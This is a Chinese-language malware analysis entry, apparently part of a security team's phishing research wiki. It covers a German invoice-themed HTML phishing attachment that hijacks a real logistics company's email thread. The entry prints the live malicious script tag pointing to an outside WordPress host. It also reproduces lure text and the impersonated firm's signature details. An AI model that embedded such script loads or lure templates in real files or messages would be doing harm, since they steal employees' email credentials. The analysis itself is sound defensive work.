# [sample] WebPhish_ReplyChainSpedition_42381393：劫持德国货运与食品企业发票会话的 WordPress 路径外链钓鱼样本

* **攻击类型**：Web 凭据钓鱼（Credential Phishing）· 往来邮件会话劫持（Email Thread Hijacking）与外部 WordPress 路径脚本加载
* **活跃时间与地区**：2026-06-01（被劫持原邮件时间戳 `Montag, 1. Juni 2026 13:45`）/ 2026-11-09（MalwareBazaar 首次捕获）· 德国（泰丁豪森 Thedinghausen / 杜伊斯堡 Duisburg 物流与贸易企业）· 单包离线实样（14,759 字节）
* **涉事软件与样本**：
  * **被劫持会话实体**：德国物流公司 **Spedition KB & Söhne GmbH**（发件签名 `Lavdim Qorri`、地址 `Braunschweiger Str. 28, 27321 Thedinghausen`、邮箱 `dispo@spedition-kb-soehne[.]de`、`info@spedition-kb-soehne[.]de`、总经理 `Kadri Bytyci`、商业登记号 `HRB Nr.: 204917 AG Walsrode`、税号 `48/202/07325`）及下游供应商 **Kurt Heinrich Kemink GmbH & Co. KG**（`ausgangsrechnung@kemink-fleisch[.]de`，发票号 `373115`），原始报告记录文件名 `Rechnung 32179.html`
  * **恶意家族**：`ReplyChain-InvoicePhish`
  * **外域脚本与跳板路径**：`https://beccamayfield[.]com/wordpress/?u=h2upnbjk4jtrjg6mlom3mby`
  * **样本 SHA-256**：`42381393330a1f7ea15e92940367f0889a6f151c9cfea1a6bca084a4565d6910`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/ReplyChain-InvoicePhish_42381393330a_42381393330a1f7ea15e92940367f0889a6f151c9cfea1a6bca084a4565d6910.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/ReplyChain-InvoicePhish_42381393330a1f7e.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：德国物流财务回复链 HTML 投递与限期付款催促

* **行为序列与强迫交互**：
  1. 攻击者以 Microsoft Word 15 导出的 HTML 附件形式（14,759 字节，原始报告记录名 `Rechnung 32179.html`）投递包含真实德国企业邮件签名的往来账单会话。
  2. 页面首行即以简短口吻催促在 `15.06 26` 前完成付款，下方完整保留物流公司 `Spedition KB & Söhne GmbH` 的地址、座机、手机、总经理、法院商业登记号、税号、德国货运通用条款声明、环保打印提示、长段保密免责声明，以及下方引用自 `Kemink-Fleisch` 的 2026-06-01 发票邮件正本，借极高的历史对话真实度消除收件人戒心。
* **真实诱骗原话 / 界面文案**：

> **【HTML 顶部催款语句与企业签名摘要】**
> * `"Bitte bis 15.06 26 bez."`（中文直译：「请在 2026 年 6 月 15 日前付款。」）
> * `"Mit freundlichen Grüßen / Lavdim Qorri / Spedition KB & Söhne GmbH / Braunschweiger Str. 28 / 27321 Thedinghausen / E-Mail: dispo@spedition-kb-soehne.de / Geschäftsführer: Kadri Bytyci / HRB Nr.: 204917 AG Walsrode / SteuerNr. 48/202/07325"`（中文直译：「谨上 / Lavdim Qorri / Spedition KB & Söhne 有限公司 / 布伦瑞克街 28 号 / 27321 泰丁豪森 / 总经理：Kadri Bytyci / 商业登记：沃尔斯罗德地方法院 HRB 204917 / 税号：48/202/07325」）
> * `"Von: Kemink-Fleisch | Rechnungsstellung <ausgangsrechnung@kemink-fleisch.de> / Betreff: Rechnung 373115 vom 31.05.2026 | Kurt Heinrich Kemink GmbH & Co. KG / Sehr geehrte Damen und Herren, anbei erhalten Sie Ihre aktuelle Rechnung."`（中文直译：「发件人：Kemink-Fleisch 开票部 / 主题：2026 年 5 月 31 日第 373115 号发票 / 尊敬的女士们、先生们，随信附上您的最新发票。」）

![阶段 1 实景（本机实拍 · 脱机浏览器实测渲染，SHA-256 前缀 42381393330a）：白底网页呈现德语付款催促“Bitte bis 15.06 26 bez.”与 Spedition KB & Söhne GmbH 完整企业签名（含地址、电话、总经理 Kadri Bytyci、HRB 登记号与税号，内嵌 cid 图片因脱机呈裂图占位）](../../assets/samples/web/42381393330a_offline_browser.png)

#### 阶段 2：签名区暗嵌外部 WordPress 路径脚本请求

* **行为序列与强迫交互**：
  1. 在 `Spedition KB & Söhne GmbH` 签名区块的环保提示语与公司徽标图片之间，攻击者悄然嵌入 `<script src="https://beccamayfield[.]com/wordpress/?u=h2upnbjk4jtrjg6mlom3mby"></script>`。
  2. 受害者在浏览器中打开该 HTML 附件阅读对账回复时，浏览器自动向 `beccamayfield[.]com/wordpress/` 发起带 23 位唯一追踪参数 `?u=h2upnbjk4jtrjg6mlom3mby` 的外部脚本加载请求，从而触发后续重定向或远程表单注入；同时正文中的公司邮箱与电话链接被统一指向 `https://mail.google.com`。
  3. 样本本体仅保留诱饵邮件文本与脚本外链，未内置密码输入框。
* **真实诱骗原话 / 界面文案**：本阶段脚本由签名区块内隐蔽 `<script>` 标签自动触发，界面无额外跳转按钮或提示文案。

#### 阶段 3：外域动态登录框与凭据采集（同序列界面参照）

* **行为序列与强迫交互**：
  1. 与同期 `8c4ce7b0` 样本一致，带 `?u=<23位追踪码>` 的 `wordpress` 路径外链通常对应托管或被入侵站点上的中继跳转器，用于在浏览器端动态展开高仿 Microsoft 365 / Excel 文档访问凭据核验窗。
  2. 诱使企业财务人员输入办公邮箱密码“解锁账单正本”，并在提交后完成口令窃取与会话接管（注：外域 `beccamayfield[.]com` 返回内容不在本地离线文件字节内，下图为同序列工作邮箱凭据核验框参照）。
* **真实诱骗原话 / 界面文案**：本地离线样本未含外域落地页内容；同序列参照弹窗提示语为 `"Protected from unauthorized access: Sign in with correct email credentials to view Document."`（中文直译：「防止未授权访问：请使用正确的邮箱凭据登录以查看文档。」）。

![阶段 3 实景（同序列界面参照 · 商务往来邮件诱饵跳转后的企业工作邮箱口令核验框）：灰色遮罩弹窗伪装 Microsoft Excel，含“Sign in with correct email credentials to view Document.”提示、预填邮箱栏、Enter Password 与绿色 View File 按钮](../../assets/samples/web/5102722bb679_offline_browser.png)

---

### 真实样本静态逆向与代码对抗特征

* **同构 Word OMML 邮件模板与隐藏样式**：复用 `Microsoft Word 15 (filtered medium)` 导出结构，甚至保留了原始邮件跟踪器的零像素隐藏占位 `<span>`（如 `font-size:1.0pt;color:white` 的 `template-DJ7dBAc_EfCqpwAiSFznEw`、`zone-1`）及 `cid:` 内嵌图引用，使其在内容体积（14,759 字节）与结构复杂度上与正常企业邮件几乎无异。
* **签名区脚本注入与超链接篡改**：

```html
<p class="MsoNormal"><b><span style="font-size:24.0pt;font-family:Webdings;color:green">P</span></b>
  ...<b><span lang="EN-US" style="...">UMWELT<o:p></o:p></span></b></p>
<script src="https://beccamayfield.com/wordpress/?u=h2upnbjk4jtrjg6mlom3mby"></script>
<p class="MsoNormal"><span ...><img ... src="cid:image002.png@01DCF32D.BE18DA90"></span>...</p>
...
E-Mail: <a href="https://mail.google.com"><span style="color:#0563C1">dispo@spedition-kb-soehne.de</span></a>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无外部权威网页报告链接（本档案为 MalwareBazaar 在野捕获离线样本逆向分析归档；关联母事件：[伪造企业电子传真eFax通知与HTML附件本地渲染模糊扫描件诱导输入办公邮箱密码案](./%5B%E4%BA%8B%E4%BB%B6%5D%20%E4%BC%AA%E9%80%A0%E4%BC%81%E4%B8%9A%E7%94%B5%E5%AD%90%E4%BC%A0%E7%9C%9FeFax%E9%80%9A%E7%9F%A5%E4%B8%8EHTML%E9%99%84%E4%BB%B6%E6%9C%AC%E5%9C%B0%E6%B8%B2%E6%9F%93%E6%A8%A1%E7%B3%8A%E6%89%AB%E6%8F%8F%E4%BB%B6%E8%AF%B1%E5%AF%BC%E8%BE%93%E5%85%A5%E5%8A%9E%E5%85%AC%E9%82%AE%E7%AE%B1%E5%AF%86%E7%A0%81%E6%A1%88.md)）
* **真实下载样本**：
  * 样本池：`MalwareBazaar_Live`（捕获日期 `2026-11-09`）
  * SHA-256：`42381393330a1f7ea15e92940367f0889a6f151c9cfea1a6bca084a4565d6910`
  * 本地样本总库（原始压缩包）：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/ReplyChain-InvoicePhish_42381393330a_42381393330a1f7ea15e92940367f0889a6f151c9cfea1a6bca084a4565d6910.zip`
  * 本地样本总库（解包载荷）：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/ReplyChain-InvoicePhish_42381393330a1f7e.html`
  * 语料归档路径：[42381393330a1f7ea15e92940367f0889a6f151c9cfea1a6bca084a4565d6910.html](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/42381393330a1f7e/42381393330a1f7ea15e92940367f0889a6f151c9cfea1a6bca084a4565d6910.html) / [42381393330a1f7ea15e92940367f0889a6f151c9cfea1a6bca084a4565d6910.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/42381393330a1f7e/42381393330a1f7ea15e92940367f0889a6f151c9cfea1a6bca084a4565d6910.zip)
